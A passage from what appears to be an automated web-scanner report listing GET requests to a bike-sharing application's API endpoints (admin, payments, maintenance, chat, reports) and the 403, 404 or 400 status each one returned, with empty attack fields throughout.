* URL: http://frontend/api/admin/flota/inventario
  * Node Name: `http://frontend/api/admin/flota/inventario`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inventario/
  * Node Name: `http://frontend/api/admin/flota/inventario/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/rebalanceo
  * Node Name: `http://frontend/api/admin/flota/rebalanceo`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/rebalanceo/
  * Node Name: `http://frontend/api/admin/flota/rebalanceo/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/rebalanceo/1167754614581303007
  * Node Name: `http://frontend/api/admin/flota/rebalanceo/1167754614581303007`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento
  * Node Name: `http://frontend/api/admin/mantenimiento`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/
  * Node Name: `http://frontend/api/admin/mantenimiento/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/3909385061367619933
  * Node Name: `http://frontend/api/admin/mantenimiento/3909385061367619933`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/10
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/10/
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/10/8624326490527992135
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/10/8624326490527992135`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/10/historial
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/10/historial`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/10/historial/
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/10/historial/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/bicicletas/2093452795336014221
  * Node Name: `http://frontend/api/admin/mantenimiento/bicicletas/2093452795336014221`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes%3Festado=http%253A%252F%252Fwww.google.com%252F
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes (estado)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes%3Festado=ABIERTA
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes (estado)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/10
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/10/
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/10/371831017819689245
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/10/371831017819689245`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/ordenes/8801236517184432066
  * Node Name: `http://frontend/api/admin/mantenimiento/ordenes/8801236517184432066`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/service-vencidos
  * Node Name: `http://frontend/api/admin/mantenimiento/service-vencidos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mantenimiento/service-vencidos/
  * Node Name: `http://frontend/api/admin/mantenimiento/service-vencidos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mensajes-muertos
  * Node Name: `http://frontend/api/admin/mensajes-muertos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/mensajes-muertos/
  * Node Name: `http://frontend/api/admin/mensajes-muertos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/mensajes-muertos/7517561640201052651
  * Node Name: `http://frontend/api/admin/mensajes-muertos/7517561640201052651`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos
  * Node Name: `http://frontend/api/admin/pagos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos%3Festado=PENDIENTE&concepto=TIEMPO_EXTRA&q=q&desde=desde&hasta=hasta&pagina=0&tamano=50
  * Node Name: `http://frontend/api/admin/pagos (concepto,desde,estado,hasta,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/
  * Node Name: `http://frontend/api/admin/pagos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/10
  * Node Name: `http://frontend/api/admin/pagos/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/10/
  * Node Name: `http://frontend/api/admin/pagos/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/10/745232049346530329
  * Node Name: `http://frontend/api/admin/pagos/10/745232049346530329`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/7221754477513210535
  * Node Name: `http://frontend/api/admin/pagos/7221754477513210535`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/conciliacion%3Fdesde=desde&hasta=hasta
  * Node Name: `http://frontend/api/admin/pagos/conciliacion (desde,hasta)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/conciliacion/
  * Node Name: `http://frontend/api/admin/pagos/conciliacion/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks
  * Node Name: `http://frontend/api/admin/pagos/webhooks`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks%3Fresultado=http%253A%252F%252Fwww.google.com%252F&pagina=0&tamano=50
  * Node Name: `http://frontend/api/admin/pagos/webhooks (pagina,resultado,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks%3Fresultado=RECIBIDO&pagina=0&tamano=50
  * Node Name: `http://frontend/api/admin/pagos/webhooks (pagina,resultado,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/
  * Node Name: `http://frontend/api/admin/pagos/webhooks/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/10
  * Node Name: `http://frontend/api/admin/pagos/webhooks/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/10/
  * Node Name: `http://frontend/api/admin/pagos/webhooks/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/10/2703554596253806659
  * Node Name: `http://frontend/api/admin/pagos/webhooks/10/2703554596253806659`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/pagos/webhooks/7725324529479480987
  * Node Name: `http://frontend/api/admin/pagos/webhooks/7725324529479480987`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/sistema
  * Node Name: `http://frontend/api/admin/sistema`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/sistema/
  * Node Name: `http://frontend/api/admin/sistema/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones
  * Node Name: `http://frontend/api/admin/suscripciones`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/
  * Node Name: `http://frontend/api/admin/suscripciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/2597952042834822850
  * Node Name: `http://frontend/api/admin/suscripciones/2597952042834822850`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/vencimientos
  * Node Name: `http://frontend/api/admin/suscripciones/vencimientos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/vencimientos/
  * Node Name: `http://frontend/api/admin/suscripciones/vencimientos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/suscripciones/vencimientos/5312821609781002247
  * Node Name: `http://frontend/api/admin/suscripciones/vencimientos/5312821609781002247`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/almacenes
  * Node Name: `http://frontend/api/almacenes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/almacenes/
  * Node Name: `http://frontend/api/almacenes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/almacenes/10
  * Node Name: `http://frontend/api/almacenes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/almacenes/10/
  * Node Name: `http://frontend/api/almacenes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/almacenes/5402290791246012253
  * Node Name: `http://frontend/api/almacenes/5402290791246012253`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/anclajes
  * Node Name: `http://frontend/api/anclajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/
  * Node Name: `http://frontend/api/anclajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10
  * Node Name: `http://frontend/api/anclajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/
  * Node Name: `http://frontend/api/anclajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/8694450966274786632
  * Node Name: `http://frontend/api/anclajes/10/8694450966274786632`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/4888350453598327136
  * Node Name: `http://frontend/api/anclajes/4888350453598327136`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/auth
  * Node Name: `http://frontend/api/auth`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/auth/
  * Node Name: `http://frontend/api/auth/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/auth/6301565415442737275
  * Node Name: `http://frontend/api/auth/6301565415442737275`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/auth/me/
  * Node Name: `http://frontend/api/auth/me/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/
  * Node Name: `http://frontend/api/bicicletas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/
  * Node Name: `http://frontend/api/bicicletas/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/7000292690608836779
  * Node Name: `http://frontend/api/bicicletas/10/7000292690608836779`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/7248286994814273253
  * Node Name: `http://frontend/api/bicicletas/7248286994814273253`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat
  * Node Name: `http://frontend/api/chat`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/
  * Node Name: `http://frontend/api/chat/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10
  * Node Name: `http://frontend/api/chat/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10/
  * Node Name: `http://frontend/api/chat/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10/2382946064169241208
  * Node Name: `http://frontend/api/chat/10/2382946064169241208`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes
  * Node Name: `http://frontend/api/chat/10/mensajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes/
  * Node Name: `http://frontend/api/chat/10/mensajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes/8966894366717593004
  * Node Name: `http://frontend/api/chat/10/mensajes/8966894366717593004`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes/nuevos
  * Node Name: `http://frontend/api/chat/10/mensajes/nuevos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/chat/10/mensajes/nuevos/
  * Node Name: `http://frontend/api/chat/10/mensajes/nuevos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/chat/560969163858425739
  * Node Name: `http://frontend/api/chat/560969163858425739`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/cupones
  * Node Name: `http://frontend/api/cupones`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/cupones/
  * Node Name: `http://frontend/api/cupones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/cupones/3897081713018695279
  * Node Name: `http://frontend/api/cupones/3897081713018695279`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/cupones/validar%3Fcodigo=codigo&membresiaId=http%253A%252F%252Fwww.google.com%252F
  * Node Name: `http://frontend/api/cupones/validar (codigo,membresiaId)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/cupones/validar%3Fcodigo=codigo&membresiaId=10
  * Node Name: `http://frontend/api/cupones/validar (codigo,membresiaId)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/cupones/validar/
  * Node Name: `http://frontend/api/cupones/validar/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/docs/
  * Node Name: `http://frontend/api/docs/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/
  * Node Name: `http://frontend/api/estaciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/
  * Node Name: `http://frontend/api/estaciones/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/8778440430258766063
  * Node Name: `http://frontend/api/estaciones/10/8778440430258766063`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/anclajes/
  * Node Name: `http://frontend/api/estaciones/10/anclajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/7054989503082336907
  * Node Name: `http://frontend/api/estaciones/7054989503082336907`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/
  * Node Name: `http://frontend/api/membresias/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/
  * Node Name: `http://frontend/api/membresias/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/1255027116333118461
  * Node Name: `http://frontend/api/membresias/10/1255027116333118461`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/historial-precios
  * Node Name: `http://frontend/api/membresias/10/historial-precios`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/historial-precios/
  * Node Name: `http://frontend/api/membresias/10/historial-precios/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/8356573416992145070
  * Node Name: `http://frontend/api/membresias/8356573416992145070`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/migraciones
  * Node Name: `http://frontend/api/migraciones`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/migraciones/
  * Node Name: `http://frontend/api/migraciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/migraciones/1370888639050627360
  * Node Name: `http://frontend/api/migraciones/1370888639050627360`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/migraciones/plantilla
  * Node Name: `http://frontend/api/migraciones/plantilla`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/migraciones/plantilla/
  * Node Name: `http://frontend/api/migraciones/plantilla/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo
  * Node Name: `http://frontend/api/monitoreo`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/
  * Node Name: `http://frontend/api/monitoreo/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/4425296049969989592
  * Node Name: `http://frontend/api/monitoreo/4425296049969989592`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/usuarios-activos/
  * Node Name: `http://frontend/api/monitoreo/usuarios-activos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/usuarios-activos/6951840863391487654
  * Node Name: `http://frontend/api/monitoreo/usuarios-activos/6951840863391487654`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/usuarios-activos/historial
  * Node Name: `http://frontend/api/monitoreo/usuarios-activos/historial`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/monitoreo/usuarios-activos/historial/
  * Node Name: `http://frontend/api/monitoreo/usuarios-activos/historial/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/
  * Node Name: `http://frontend/api/notificaciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/10
  * Node Name: `http://frontend/api/notificaciones/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/10/
  * Node Name: `http://frontend/api/notificaciones/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/10/7652856564926913410
  * Node Name: `http://frontend/api/notificaciones/10/7652856564926913410`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/3148553601988339465
  * Node Name: `http://frontend/api/notificaciones/3148553601988339465`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/no-leidas/
  * Node Name: `http://frontend/api/notificaciones/no-leidas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/
  * Node Name: `http://frontend/api/pagos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/10
  * Node Name: `http://frontend/api/pagos/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/pagos/10/
  * Node Name: `http://frontend/api/pagos/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/10/1676498442680699045
  * Node Name: `http://frontend/api/pagos/10/1676498442680699045`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/7941864718859212004
  * Node Name: `http://frontend/api/pagos/7941864718859212004`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/pasarela/
  * Node Name: `http://frontend/api/pagos/pasarela/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook
  * Node Name: `http://frontend/api/pagos/webhook`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/
  * Node Name: `http://frontend/api/pagos/webhook/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/pagos/webhook/7671542286400884453
  * Node Name: `http://frontend/api/pagos/webhook/7671542286400884453`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/ping/
  * Node Name: `http://frontend/api/ping/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes
  * Node Name: `http://frontend/api/reportes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/
  * Node Name: `http://frontend/api/reportes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/753419575338498368
  * Node Name: `http://frontend/api/reportes/753419575338498368`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/area
  * Node Name: `http://frontend/api/reportes/area`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/area/
  * Node Name: `http://frontend/api/reportes/area/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/area/16667865281706447
  * Node Name: `http://frontend/api/reportes/area/16667865281706447`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/area/csv%3Ftabla=tabla&desde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/area/csv (agrupar,comparar,desde,hasta,incluirPrueba,tabla)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/reportes/area/csv%3Ftabla=tabla&desde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/area/csv (agrupar,comparar,desde,hasta,incluirPrueba,tabla)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/area/csv/
  * Node Name: `http://frontend/api/reportes/area/csv/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/comercial%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/comercial (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
